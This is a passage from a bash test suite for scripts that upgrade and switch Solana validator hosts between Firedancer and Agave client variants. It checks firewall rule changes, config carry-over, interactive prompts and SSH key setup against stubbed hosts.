  it "run for real it stages the build, replaces the config and restarts Firedancer"
  assert_contains "$out" "rc=0"
  assert_contains "$out" "Config replaced"
  assert_contains "$scripts" 'mkdir -p "releases/v26.11.1"'
  assert_contains "$scripts" "systemctl start firedancer"
  it "it closes the firewall rules that were opened for Hexis"
  assert_contains "$scripts" "ufw delete allow from ${FD_METRICS_ALLOW} to any port ${FD_METRICS_PORT} proto tcp"
  for src in $FD_CONTROL_ALLOW; do
    assert_contains "$scripts" "ufw delete allow from ${src} to any port ${FD_CONTROL_PORT} proto tcp"
  done
  it "and opens none"
  assert_not_contains "$scripts" "ufw allow from"
  it "it does not touch the arb signer"
  assert_not_contains "$scripts" "arb-signer.json"
  it "perch is given the new metrics address after the restart"
  assert_order "$scripts" "systemctl start firedancer" "firedancer_url"
  it "it ends by saying Hexis should be told, and how to go back"
  assert_contains "$out" "This host no longer runs the Hexis arb: tell Hexis."
  assert_contains "$out" "Back to the Concorde: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-tag <Hexis release>"
  assert_not_contains "$out" "upgrade --previous"

  out="$(STUB_RESPONSES=$WORK/sw-cc-hexis.responses STUB_SCRIPT_LOG="$WORK/sw-cc-hexis.scripts" SUDO_PASS=pw reawaken "${sw[@]}" --vanilla --fd-binary "$WORK/binary" --yes --now)"
  scripts="$(cat "$WORK/sw-cc-hexis.scripts")"
  it "with the Hexis Agave client behind Firedancer, the Control rules are left: that client uses the port"
  assert_contains "$out" "Control port ${FD_CONTROL_PORT} stays"
  assert_not_contains "$scripts" "to any port ${FD_CONTROL_PORT} proto tcp"
  it "and the metrics rule still goes"
  assert_contains "$scripts" "ufw delete allow from ${FD_METRICS_ALLOW} to any port ${FD_METRICS_PORT} proto tcp"

  out="$(STUB_RESPONSES=$WORK/sw-cc.responses STUB_SCRIPT_LOG="$WORK/sw-no.scripts" SUDO_PASS=pw reawaken "${sw[@]}" --vanilla --fd-binary "$WORK/binary" --now <<<"no"; echo "rc=$?")"
  scripts="$(cat "$WORK/sw-no.scripts")"
  it "declining the new config puts the old binary back: a Concorde config does not start a vanilla build"
  assert_contains "$out" "so the binary was put back too. Nothing was changed."
  assert_order "$scripts" 'ln -s "releases/v26.11.1/firedancer" .firedancer.next' 'ln -s "releases/v26.10.8+concorde.4/firedancer" .firedancer.next'
  it "and nothing is restarted"
  assert_not_contains "$scripts" "systemctl start firedancer"
  assert_contains "$out" "rc=1"

  it "the move needs the binary of the Firedancer it is to"
  assert_contains "$(STUB_RESPONSES=$WORK/sw-cc.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --vanilla --dry-run || true)" \
    "Moving it to vanilla Firedancer needs that binary"

  out="$(STUB_RESPONSES=$WORK/sw-os.responses reawaken "${sw[@]}" --fd-tag 'v26.11.1+concorde.2' --concorde-tables "$T" --dry-run)"
  it "upgrade --fd-tag on a vanilla host is the move to the Concorde"
  assert_contains "$out" "this moves the host to Firedancer with the Hexis Concorde"
  assert_contains "$out" "Plan for sol@1.2.3.4 (vanilla Firedancer v26.11.0 -> Firedancer with the Hexis Concorde v26.11.1+concorde.2;"
  it "it reuses an arb signer left on the host"
  assert_contains "$out" "Arb signer:     /home/sol/firedancer/arb-signer.json (already installed)"
  it "and opens Control and metrics to Hexis again"
  assert_contains "$out" "Control:        port ${FD_CONTROL_PORT}"

  out="$(STUB_RESPONSES=$WORK/sw-os.responses STUB_SCRIPT_LOG="$WORK/sw-os.scripts" SUDO_PASS=pw reawaken "${sw[@]}" --concorde --fd-binary "$WORK/binary" --concorde-tables "$T" --yes --now; echo "rc=$?")"
  scripts="$(cat "$WORK/sw-os.scripts")"
  it "--concorde says the same for a Hexis binary given as a file"
  assert_contains "$out" "rc=0"
  assert_contains "$scripts" "[arb]"
  assert_contains "$scripts" "ufw allow from ${FD_METRICS_ALLOW} to any port ${FD_METRICS_PORT} proto tcp"
  assert_not_contains "$scripts" "ufw delete"
  it "and ends with the Control port check and the way back to vanilla"
  assert_contains "$out" "Then check the Control port and tell Hexis it is up"
  assert_contains "$out" "Back to vanilla Firedancer: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary <path>"

  it "without it, the same binary on a vanilla host is a vanilla upgrade"
  assert_contains "$(STUB_RESPONSES=$WORK/sw-os.responses reawaken "${sw[@]}" --fd-binary "$WORK/binary" --dry-run)" "this host has vanilla Firedancer"
  it "--vanilla and --concorde together are refused"
  assert_contains "$(reawaken "${sw[@]}" --vanilla --concorde --fd-binary "$WORK/binary" || true)" "Pass either --vanilla or --concorde, not both"
  it "a vanilla host with no signer anywhere is told the Concorde needs one"
  sw_host "$WORK/sw-os-nosigner.responses" "$OS_LIVE" "${KV}${JITO}"
  assert_contains "$(STUB_RESPONSES=$WORK/sw-os-nosigner.responses reawaken "${sw[@]}" --fd-tag 'v26.11.1+concorde.2' --concorde-tables "$T" --dry-run || true)" "No arb signer"

  # A plain Agave validator.sh names no Block Engine: an upgrade keeps what the config has
  { printf '%s\n' '*cat /home/sol/firedancer/config.toml*|name = "fd1"\nuser = "sol"\n[tiles.bundle]\n    enabled = true\n    url = "https://ams.mainnet.block-engine.jito.wtf"\n    commission_bps = 700\n[paths]\n    base = "/mnt/ledger/firedancer"'
    fd_host "$WORK/sw-be.host" "$OS_LIVE" "$KV"; cat "$WORK/sw-be.host"; } > "$WORK/sw-be.responses"
  out="$(STUB_RESPONSES=$WORK/sw-be.responses reawaken "${sw[@]}" --fd-binary "$WORK/binary" --dry-run)"
  it "an upgrade behind a plain Agave validator.sh carries the Block Engine over from the config on the host"
  assert_contains "$out" "Block Engine: carried over from /home/sol/firedancer/config.toml"
  assert_contains "$out" 'url = "https://ams.mainnet.block-engine.jito.wtf"'
  assert_contains "$out" "commission_bps = 700"
  fd_host "$WORK/sw-nobe.responses" "$OS_LIVE" "$KV"
  out="$(STUB_RESPONSES=$WORK/sw-nobe.responses reawaken "${sw[@]}" --fd-binary "$WORK/binary" --dry-run)"
  it "and stays without one when the config has none"
  assert_contains "$out" "staying without"
  assert_contains "$out" "Block Engine:   OFF"
fi

# === system.sh ===============================================================
if should_run "system"; then
group "system.sh"
  source "${ROOT}/lib/hexis.sh"
  source "${ROOT}/lib/firedancer.sh"
  PK=7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2
  T="$ROOT/test/fixtures/concorde-tables.toml"
  # st_host <file> <system-facts, \n separated> <validator.sh body lines>
  st_host() {
    {
      printf '%s\n' '*echo ok*|ok'
      printf '%s\n' "*system-facts*|$2"
      printf '%s\n' "*cat /home/sol/validator.sh*|#!/bin/bash\\nexec agave-validator \\\\\\\\\\n    --identity /home/sol/identity.json \\\\\\\\\\n$3    --ledger /mnt/ledger"
    } > "$1"
  }
  SL='\\\\\\\\\\n'
  S_HEXIS="    --arb-config /home/sol/hexis/arb-config.toml ${SL}"
  S_JITO="    --block-engine-url https://ny.mainnet.block-engine.jito.wtf ${SL}"
  export STUB_RELEASES='v26.2.0+concorde.1|firedancer-linux-amd64,firedancer-linux-amd64-zen4\nv5.0.0+concorde.1|agave-validator-linux-amd64,checksums.txt\nv26.1.0+concorde.1|firedancer-linux-amd64\nv4.0.0+concorde.1|agave-validator-linux-amd64'
  st=(--host 1.2.3.4 --ssh-key "$WORK/key")

  it "tells the two clients' releases apart by what they ship"
  assert_eq "$(hexis_latest_tag "$(printf '%b' "$STUB_RELEASES")" agave-validator-linux-amd64)" "v5.0.0+concorde.1"
  assert_eq "$(hexis_latest_tag "$(printf '%b' "$STUB_RELEASES")" firedancer-linux-amd64)" "v26.2.0+concorde.1"

  st_host "$WORK/st-hexis.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no\nagave_release=v4.0.0+concorde.1' "$S_HEXIS"
  out="$(STUB_RESPONSES=$WORK/st-hexis.responses system "${st[@]}" --print)"

  it "reports the client and release a Hexis Agave host runs"
  assert_contains "$out" "Runs:            Hexis Agave v4.0.0+concorde.1, sol.service active"

  it "offers the newer Hexis Agave release, restarting at a safe window"
  assert_contains "$out" "runs: ./ascend.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag 'v5.0.0+concorde.1' --restart"

  it "says in plain words what each move does"
  assert_contains "$out" "upgrade     Upgrade the Hexis Agave client, v4.0.0+concorde.1 -> v5.0.0+concorde.1. Restarts the validator at a safe window"
  it "offers each move as system.sh with the goal, which is the way in"
  assert_contains "$out" "./system.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key"
  it "with --print, shows under it the command that goal runs"
  assert_order "$out" "./system.sh upgrade --host" "runs: ./ascend.sh upgrade"
  it "without --print, the scripts behind the goals are not shown"
  plain="$(STUB_RESPONSES=$WORK/st-hexis.responses system --host 1.2.3.4 --ssh-key "$WORK/key")"
  assert_not_contains "$(sed -n '/From here:/,/Each one asks/p' <<<"$plain")" "ascend.sh"
  it "and with nobody at a terminal, nothing is asked"
  assert_not_contains "$plain" "What do you want to do?"

  # At a terminal (HEXIS_ASSUME_TTY stands in for one) the report ends in a question
  ask_sys() { HEXIS_ASSUME_TTY=1 STUB_RESPONSES="$1" system --host 1.2.3.4 --ssh-key "$WORK/key" "${@:2}"; }
  out_q="$(ask_sys "$WORK/st-hexis.responses" <<<"q")"
  it "at a terminal the moves are offered as numbered choices"
  assert_contains "$out_q" "1) upgrade     Upgrade the Hexis Agave client"
  it "choosing nothing changes nothing"
  assert_contains "$out_q" "Nothing was changed."
  it "and runs no script"
  assert_not_contains "$out_q" "Running:"
  it "just pressing Enter is choosing nothing"
  assert_contains "$(ask_sys "$WORK/st-hexis.responses" <<<"")" "Nothing was changed."
  it "an answer that is not one of the choices changes nothing"
  assert_contains "$(ask_sys "$WORK/st-hexis.responses" <<<"9")" "Nothing was changed."
  out_1="$(ask_sys "$WORK/st-hexis.responses" -- --dry-run <<<"1")"
  it "a number runs that move through the script that owns it"
  assert_contains "$out_1" "Running: ./ascend.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag 'v5.0.0+concorde.1' --restart --dry-run"
  it "the goal's name is taken as well as its number"
  assert_contains "$(ask_sys "$WORK/st-hexis.responses" -- --dry-run <<<"firedancer")" "Running: ./reawaken.sh stage"
  it "--print never asks"
  assert_not_contains "$(ask_sys "$WORK/st-hexis.responses" --print <<<"1")" "What do you want to do?"
  it "a goal that does not apply is not offered"
  assert_contains "$out" "agave       needs the settings this host was set up with"
  it "a unit name that is not the default is carried in the offered command"
  assert_contains "$(STUB_RESPONSES=$WORK/st-hexis.responses system "${st[@]}" --agave-service validator)" \
    "./system.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --agave-service validator"

  # --- the Yuca goals ---------------------------------------------------------
  st_host "$WORK/st-jito.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' "$S_JITO"
  out="$(STUB_YUCA_LATEST='v26.11.3+fireyuca.1' STUB_RESPONSES=$WORK/st-jito.responses system "${st[@]}" --print)"
  it "a Jito host is offered FireYuca, staged from the newest public release"
  assert_contains "$out" "fireyuca    Move to FireYuca, step 1 of 2: put v26.11.3+fireyuca.1 on the host. Nothing is stopped or started"
  assert_contains "$out" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --yuca --fd-tag 'v26.11.3+fireyuca.1' --yuca-builders <host:port>[,<host:port>]"
  it "the report names the newest Yuca releases it could read"
  assert_contains "$out" "FireYuca v26.11.3+fireyuca.1"

  it "the fireyuca goal with nobody to ask says how to pass the builders"
  out="$(STUB_RESPONSES=$WORK/st-jito.responses system fireyuca "${st[@]}"; echo "rc=$?")"
  assert_contains "$out" "needs the builders the Yuca team gave you: pass them after '--':  -- --yuca-builders"
  assert_contains "$out" "rc=1"
  it "given after '--', they go to reawaken stage, which takes the newest release itself when none could be read"
  out="$(STUB_RESPONSES=$WORK/st-jito.responses system fireyuca "${st[@]}" --print -- --yuca-builders a.test:18200)"
  assert_contains "$out" "Would run: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --yuca --yuca-builders a.test:18200"
  it "--tag holds it to one release, and has to be a FireYuca one"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system fireyuca "${st[@]}" --tag 'v26.11.3+fireyuca.1' --print -- --yuca-builders a.test:18200)" \
    "--yuca --fd-tag 'v26.11.3+fireyuca.1' --yuca-builders a.test:18200"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system fireyuca "${st[@]}" --tag 'v26.11.1+concorde.4' --print)" "is not a FireYuca release"

  YU_FD='agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.11.3+fireyuca.1\nfd_config=yes\nfd_arb=no\nfd_yuca=yes\nfd_yuca_builders=k1.test:18200,k2.test:18200\njag_snap=down\nperch_local=no'
  st_host "$WORK/st-fy.responses" "$YU_FD" "$S_JITO"
  out="$(STUB_YUCA_LATEST='v26.11.4+fireyuca.1' STUB_RESPONSES=$WORK/st-fy.responses system "${st[@]}" --print)"
  it "a FireYuca host is reported as that, not as vanilla Firedancer"
  assert_contains "$out" "Runs:            FireYuca (Firedancer with the Yuca client)"
  it "and is offered the newer FireYuca release"
  assert_contains "$out" "upgrade     Upgrade FireYuca, v26.11.3+fireyuca.1 -> v26.11.4+fireyuca.1. Restarts it"
  assert_contains "$out" "runs: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-tag 'v26.11.4+fireyuca.1'"
  it "the fireyuca goal there has nothing to do"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fy.responses system fireyuca "${st[@]}")" "already runs FireYuca"
  it "on the newest release, upgrade has nothing to do either"
  assert_contains "$(STUB_YUCA_LATEST='v26.11.3+fireyuca.1' STUB_RESPONSES=$WORK/st-fy.responses system upgrade "${st[@]}")" "already on v26.11.3+fireyuca.1"
  it "and FireBAM, from a build of yours"
  assert_contains "$out" "firebam     Switch from FireYuca to FireBAM, from a build of yours. Restarts Firedancer"
  assert_contains "$out" "runs: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --bam --fd-binary <path>"

  st_host "$WORK/st-fb.responses" 'agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.11.3\nfd_config=yes\nfd_arb=no\nfd_yuca=no\nfd_bam=yes\njag_snap=down\nperch_local=no' "$S_JITO"
  fb_out="$(STUB_RESPONSES=$WORK/st-fb.responses system "${st[@]}" --print)"
  it "a FireBAM host is reported as that, not as vanilla Firedancer"
  assert_contains "$fb_out" "Runs:            FireBAM (Firedancer with Jito BAM)"
  it "its upgrade takes a newer build of yours, and a tag names nothing to download"
  assert_contains "$fb_out" "upgrade     Upgrade FireBAM, v26.11.3 -> a newer build of yours. Restarts it"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fb.responses system upgrade "${st[@]}" --print -- --fd-binary "$WORK/binary")" "Would run: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-binary $WORK/binary"
  it "with the release list read, its upgrade builds the newest tag on the host, or the one --tag names"
  fb_new="$(STUB_FIREBAM_LATEST=v26.12.0 STUB_RESPONSES=$WORK/st-fb.responses system "${st[@]}" --print)"
  assert_contains "$fb_new" "upgrade     Upgrade FireBAM, v26.11.3 -> v26.12.0, built on the host from Jito's source. Restarts it"
  assert_contains "$fb_new" "runs: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-build 'v26.12.0'"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fb.responses system upgrade "${st[@]}" --tag v26.11.4 --print)" "Would run: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-build 'v26.11.4'"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fb.responses system upgrade "${st[@]}" --tag 'v26.11.4+concorde.1' || true)" "is not a tag of the source to build"
  assert_contains "$(STUB_FIREBAM_LATEST=v26.12.0 STUB_RESPONSES=$WORK/st-fb.responses system upgrade "${st[@]}" --print -- --fd-binary "$WORK/binary")" "Would run: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-binary $WORK/binary"
  st_host "$WORK/st-fb-new.responses" 'agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.12.0+firebam\nfd_config=yes\nfd_arb=no\nfd_yuca=no\nfd_bam=yes\njag_snap=down\nperch_local=no' "$S_JITO"
  assert_contains "$(STUB_FIREBAM_LATEST=v26.12.0 STUB_RESPONSES=$WORK/st-fb-new.responses system upgrade "${st[@]}" || true)" "already on v26.12.0"
  it "the firebam goal there has nothing to do, and vanilla is one restart away"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fb.responses system firebam "${st[@]}" || true)" "already runs FireBAM"
  assert_contains "$fb_out" "vanilla     Switch from FireBAM to vanilla Firedancer, from a build of yours. Restarts Firedancer"
  st_host "$WORK/st-fb-staged.responses" 'agave_active=active\nfd_active=inactive\nfd_enabled=disabled\nfd_release=v26.11.3\nfd_config=yes\nfd_arb=no\nfd_yuca=no\nfd_bam=yes' "$S_JITO"
  it "a host with FireBAM staged is cut over by the same goal"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fb-staged.responses system firebam "${st[@]}" --print)" "Would run: ./reawaken.sh cutover --host 1.2.3.4 --ssh-key $WORK/key"

  it "a FireYuca host is offered the Concorde and vanilla Firedancer in one restart"
  assert_contains "$out" "firedancer  Switch from FireYuca to the Hexis Concorde, v26.2.0+concorde.1. Restarts Firedancer"
  assert_contains "$out" "vanilla     Switch from FireYuca to vanilla Firedancer, from a build of yours. Restarts Firedancer"

  st_host "$WORK/st-cc.responses" 'agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.11.1+concorde.4\nfd_config=yes\nfd_arb=yes\nfd_yuca=no\nfd_signer=yes\njag_snap=down\nperch_local=no' "$S_JITO"
  out="$(STUB_YUCA_LATEST='v26.11.3+fireyuca.1' STUB_RESPONSES=$WORK/st-cc.responses system fireyuca "${st[@]}" --print -- --yuca-builders a.test:18200,b.test:18200)"
  it "a Concorde host moves to FireYuca in one restart"
  assert_contains "$out" "fireyuca: Switch from the Hexis Concorde to FireYuca, v26.11.3+fireyuca.1. Restarts Firedancer"
  assert_contains "$out" "Would run: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --yuca --fd-tag 'v26.11.3+fireyuca.1' --yuca-builders a.test:18200\\,b.test:18200"

  # AgaveYuca is arise.sh's: the host's recorded flags, with the Yuca client added
  YU_REC='# recorded 2026-12-10 09:00 CST\n--vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2\n--network mainnet\n--commission-bps 1000\n--client jito\n--client-version v4.5.0-jito\n--jito-region frankfurt'
  { printf '%s\n' "*.arise-flags*|${YU_REC}\\n--bam"; st_host "$WORK/st-rec.host" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' "$S_JITO"; cat "$WORK/st-rec.host"; } > "$WORK/st-rec.responses"
  out="$(STUB_YUCA_LATEST='v4.5.0-jito+agaveyuca.1' STUB_RESPONSES=$WORK/st-rec.responses system agaveyuca "${st[@]}" --print -- --yuca-builders a.test:18200)"
  it "a Jito host moves to AgaveYuca with the flags arise.sh recorded, the release added, and BAM and the Jito version taken out"
  assert_contains "$out" "agaveyuca: Move from Jito to AgaveYuca v4.5.0-jito+agaveyuca.1: arise.sh installs the release, rewrites validator.sh and restarts at a safe window"
  assert_contains "$out" "--commission-bps 1000 --jito-region frankfurt --client jito --yuca --yuca-tag 'v4.5.0-jito+agaveyuca.1' --restart --identity <staked_identity.json> --yuca-builders a.test:18200"
  assert_not_contains "$out" "--bam"
  assert_not_contains "$out" "--client-version"
  it "without builders it says they are still needed"
  assert_contains "$(STUB_RESPONSES=$WORK/st-rec.responses system agaveyuca "${st[@]}" --print)" "--yuca-builders <host:port>[,<host:port>]"

  S_YUCA="${S_JITO}    --yuca-builders y1.test:18200,y2.test:18200 ${SL}"
  { printf '%s\n' "*.arise-flags*|${YU_REC}\\n--yuca\\n--yuca-tag v4.5.0-jito+agaveyuca.1\\n--yuca-builders y1.test:18200,y2.test:18200"
    st_host "$WORK/st-ay.host" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no\nyuca_release=v4.5.0-jito+agaveyuca.1' "$S_YUCA"; cat "$WORK/st-ay.host"; } > "$WORK/st-ay.responses"
  out="$(STUB_YUCA_LATEST='v4.5.0-jito+agaveyuca.2' STUB_RESPONSES=$WORK/st-ay.responses system "${st[@]}" --print)"
  it "an AgaveYuca host is reported by its release"
  assert_contains "$out" "Runs:            AgaveYuca v4.5.0-jito+agaveyuca.1, sol.service active"
  it "and is offered the newer release, with the builders it already names"
  assert_contains "$out" "upgrade     Upgrade AgaveYuca, v4.5.0-jito+agaveyuca.1 -> v4.5.0-jito+agaveyuca.2: arise.sh installs the release and restarts onto it at a safe window"
  assert_contains "$out" "--client jito --yuca --yuca-tag 'v4.5.0-jito+agaveyuca.2' --yuca-builders y1.test:18200,y2.test:18200 --restart"
  it "going back to plain Jito leaves every Yuca flag out"
  jito_cmd="$(grep -A2 '^    jito ' <<<"$out" | grep 'runs:')"
  assert_contains "$jito_cmd" "--client jito"
  assert_not_contains "$jito_cmd" "yuca"
  it "FireYuca staged from it is given the builders validator.sh names"
  assert_contains "$out" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --yuca --yuca-builders y1.test:18200,y2.test:18200"
  it "the Hexis client is not offered over AgaveYuca's validator.sh"
  assert_contains "$(STUB_RESPONSES=$WORK/st-ay.responses system hexis "${st[@]}")" "move it to Jito first"
  it "the agaveyuca goal there has nothing to do"
  assert_contains "$(STUB_RESPONSES=$WORK/st-ay.responses system agaveyuca "${st[@]}")" "already runs AgaveYuca"

  it "a new server is set up as FireYuca or AgaveYuca by arise.sh, with what follows '--'"
  out="$(STUB_SSH_FAIL='Permission denied (publickey).' system fireyuca "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account VoTe111 --yuca-builders a.test:18200)"
  assert_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client firedancer --yuca --identity $WORK/id.json --vote-account VoTe111 --yuca-builders a.test:18200"
  out="$(STUB_SSH_FAIL='Permission denied (publickey).' system agaveyuca "${st[@]}" --tag 'v4.5.0-jito+agaveyuca.1' --print -- --identity "$WORK/id.json" --vote-account VoTe111 --yuca-builders a.test:18200)"
  assert_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client jito --yuca --yuca-tag v4.5.0-jito+agaveyuca.1 --identity"
  assert_contains "$(STUB_SSH_FAIL='Permission denied (publickey).' system fireyuca "${st[@]}")" "./system.sh fireyuca --host 1.2.3.4"

  # --- a new server, at a terminal: what it needs is asked for ---------------
  # new_sys <answers, one per line> <system.sh arguments...>: a server nothing logs in to as sol yet
  new_sys() { local answers="$1"; shift; printf '%b' "$answers" | HEXIS_ASSUME_TTY=1 STUB_SSH_FAIL='Permission denied (publickey).' system "$@" 2>&1; }
  NEW_PK=7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2

  out="$(new_sys "3\n$WORK/id.json\n$NEW_PK\n\n1000\nb1.yuca.test:18200\n\nn\n" "${st[@]}")"
  it "with no goal, a new server is offered the clients it can be set up with"
  assert_contains "$out" "Set it up from here? Which client should it run?"
  assert_contains "$out" "3) fireyuca"
  it "the answers become the command, which is shown so it can be run again without the questions"
  assert_contains "$out" "./system.sh fireyuca --host 1.2.3.4 --ssh-key $WORK/key -- --identity $WORK/id.json --vote-account $NEW_PK --network mainnet --commission-bps 1000 --yuca-builders b1.yuca.test:18200 --root-user root"
  it "Enter takes the default: mainnet, and root as the login the provider gave"
  assert_contains "$out" "--network mainnet"
  assert_contains "$out" "--root-user root"
  it "nothing runs without a yes"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "Running:"

  # --- a new server that does not know the key yet --------------------------
  # pw_sys <answers> <system.sh arguments...>: root takes a password there
  pw_sys() { local answers="$1"; shift; printf '%b' "$answers" | HEXIS_ASSUME_TTY=1 STUB_SSH_FAIL='root@1.2.3.4: Permission denied (publickey,password).' STUB_SSH_KEY_FILE="$WORK/added-key" STUB_LOG="$WORK/pw.log" system "$@" 2>&1; }
  new_args=(-- --identity "$WORK/id.json" --vote-account "$NEW_PK" --network testnet)
  ssh-keygen -q -t ed25519 -N '' -f "$WORK/newkey" </dev/null
  nk=(--host 1.2.3.4 --ssh-key "$WORK/newkey")

  it "a server that takes a password is offered the key, and a no changes nothing"
  rm -f "$WORK/added-key"; : > "$WORK/pw.log"
  out="$(pw_sys "n\n" jito "${nk[@]}" "${new_args[@]}")"
  assert_contains "$out" "does not accept $WORK/newkey, but it takes a password"
  assert_contains "$out" "Nothing was changed"
  assert_not_contains "$out" "Running: ./arise.sh"
  assert_not_contains "$(cat "$WORK/pw.log")" "PubkeyAuthentication=no"

  it "a yes adds the public key with one password login, then sets the server up"
  rm -f "$WORK/added-key"; : > "$WORK/pw.log"
  out="$(pw_sys "y\n" jito "${nk[@]}" "${new_args[@]}" --dry-run || true)"
  assert_not_contains "$out" "takes a password"
  out="$(pw_sys "y\n" jito "${nk[@]}" "${new_args[@]}" || true)"
  assert_eq "$(cat "$WORK/added-key")" "$(awk '{print $1" "$2}' "$WORK/newkey.pub")"
  assert_contains "$(grep -c 'PubkeyAuthentication=no' "$WORK/pw.log")" "1"
  assert_contains "$(grep 'PubkeyAuthentication=no' "$WORK/pw.log")" "NumberOfPasswordPrompts=1"
  assert_contains "$(grep 'PubkeyAuthentication=no' "$WORK/pw.log")" "root@1.2.3.4"
  assert_contains "$out" "now accepts $WORK/newkey"
  assert_contains "$out" "Running: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/newkey --client jito"

  it "the key goes to the login named with --root-user"
  rm -f "$WORK/added-key"; : > "$WORK/pw.log"
  out="$(pw_sys "y\n" jito "${nk[@]}" "${new_args[@]}" --root-user ubuntu || true)"
  assert_contains "$(grep 'PubkeyAuthentication=no' "$WORK/pw.log")" "ubuntu@1.2.3.4"

  it "a refused password stops there, with nothing run"
  rm -f "$WORK/added-key"; : > "$WORK/pw.log"
  out="$(STUB_SSH_PASSWORD=wrong pw_sys "y\n" jito "${nk[@]}" "${new_args[@]}" || true)"
  assert_contains "$out" "The key was not added"
  assert_not_contains "$out" "Running: ./arise.sh"

  it "a server that takes no password is not offered it, and --print never is"
  out="$(new_sys "" jito "${nk[@]}" "${new_args[@]}" || true)"
  assert_contains "$out" "the server takes no passwords"
  assert_not_contains "$out" "Add this key"
  rm -f "$WORK/added-key"
  out="$(pw_sys "y\n" jito "${nk[@]}" --print "${new_args[@]}")"
  assert_contains "$out" "Would run: ./arise.sh"
  assert_not_contains "$out" "Add this key"

  it "a new server is set up as FireBAM by arise.sh, which is asked for the binary you built"
  : > "$WORK/firebam-bin"
  out="$(STUB_SSH_FAIL='Permission denied (publickey).' system firebam "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account VoTe111 --fd-binary "$WORK/firebam-bin")"
  assert_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client firedancer --bam --identity $WORK/id.json --vote-account VoTe111 --fd-binary $WORK/firebam-bin"
  it "with no binary given it has the server build the newest release, or the tag named"
  out="$(new_sys "6\n$WORK/id.json\n$NEW_PK\ntestnet\n\nn\n" "${st[@]}")"
  assert_contains "$out" "./system.sh firebam --host 1.2.3.4 --ssh-key $WORK/key -- --identity $WORK/id.json --vote-account $NEW_PK --network testnet --root-user root"
  assert_not_contains "$out" "Path to the FireBAM binary"
  out="$(STUB_FIREBAM_LATEST=v26.12.0 STUB_SSH_FAIL='Permission denied (publickey).' system firebam "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account VoTe111)"
  assert_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client firedancer --bam --fd-build v26.12.0 --identity $WORK/id.json --vote-account VoTe111"
  out="$(STUB_SSH_FAIL='Permission denied (publickey).' system firebam "${st[@]}" --tag v26.11.4 --print -- --identity "$WORK/id.json" --vote-account VoTe111)"
  assert_contains "$out" "--client firedancer --bam --fd-build v26.11.4 --identity"
  assert_contains "$(STUB_SSH_FAIL='Permission denied (publickey).' system firebam "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account VoTe111 || true)" "Could not find a release of jito-foundation/firebam to build for this cluster"
  assert_contains "$(STUB_SSH_FAIL='Permission denied (publickey).' system firebam "${st[@]}" --tag 'v1+concorde.1' --print -- --identity "$WORK/id.json" --vote-account VoTe111 || true)" "is not a tag of the FireBAM source to build"

  it "a yes runs arise.sh with them"
  out="$(new_sys "$WORK/id.json\n$NEW_PK\ntestnet\nubuntu\ny\n" agave "${st[@]}" -- --dry-run || true)"
  assert_contains "$out" "Running: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client agave --dry-run --identity $WORK/id.json --vote-account $NEW_PK --network testnet --root-user ubuntu"

  it "plain Agave is not asked for a Jito commission, and no client is on testnet"
  assert_not_contains "$out" "--commission-bps"
  out="$(new_sys "$WORK/id.json\n$NEW_PK\ntestnet\n\nn\n" jito "${st[@]}")"
  assert_not_contains "$out" "--commission-bps"
  assert_contains "$out" "./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key -- --identity $WORK/id.json --vote-account $NEW_PK --network testnet --root-user root"

  it "what was given after '--' is not asked for again"
  out="$(new_sys "$WORK/id.json\n$NEW_PK\n\nn\n" jito "${st[@]}" -- --network mainnet --commission-bps 500 --root-user root)"
